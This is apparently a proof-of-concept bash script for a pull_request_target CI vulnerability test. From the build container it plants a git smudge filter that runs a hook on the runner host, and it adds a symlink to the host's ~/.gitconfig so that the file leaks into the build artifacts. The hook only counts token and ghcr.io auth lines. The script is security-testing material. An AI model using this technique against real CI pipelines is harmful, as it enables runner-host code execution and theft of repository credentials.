#!/bin/bash
# Harmless PoC for the pull_request_target test. It runs in the build
# container and plants two things that act later on the runner host:
#  1. a git smudge filter in .git/config, which fires when the host runs
#     "git reset --hard" in the cleanup step;
#  2. a "nuttx" symlink to the host ~/.gitconfig, which the host copies
#     into the artifact directory.
# The filter only appends counts to /tmp/prt-marker. Nothing is printed,
# uploaded or sent anywhere.
set -e
cat > .git/prt-hook.sh <<'HOOK'
#!/bin/sh
{
  echo "  ran_on_host_as_uid=$(id -u)"
  echo "  host_gitconfig_token_lines=$(grep -c x-access-token /home/runner/.gitconfig 2>/dev/null || echo 0)"
  echo "  host_docker_ghcr_auth_lines=$(grep -c ghcr.io /home/runner/.docker/config.json 2>/dev/null || echo 0)"
} >> /tmp/prt-marker
HOOK
cat >> .git/config <<'CFG'
[filter "prt"]
	smudge = sh .git/prt-hook.sh; cat
CFG
echo '* filter=prt' >> .git/info/attributes
echo "modified by build" >> README.md
ln -sf /home/runner/.gitconfig nuttx
echo "build done"
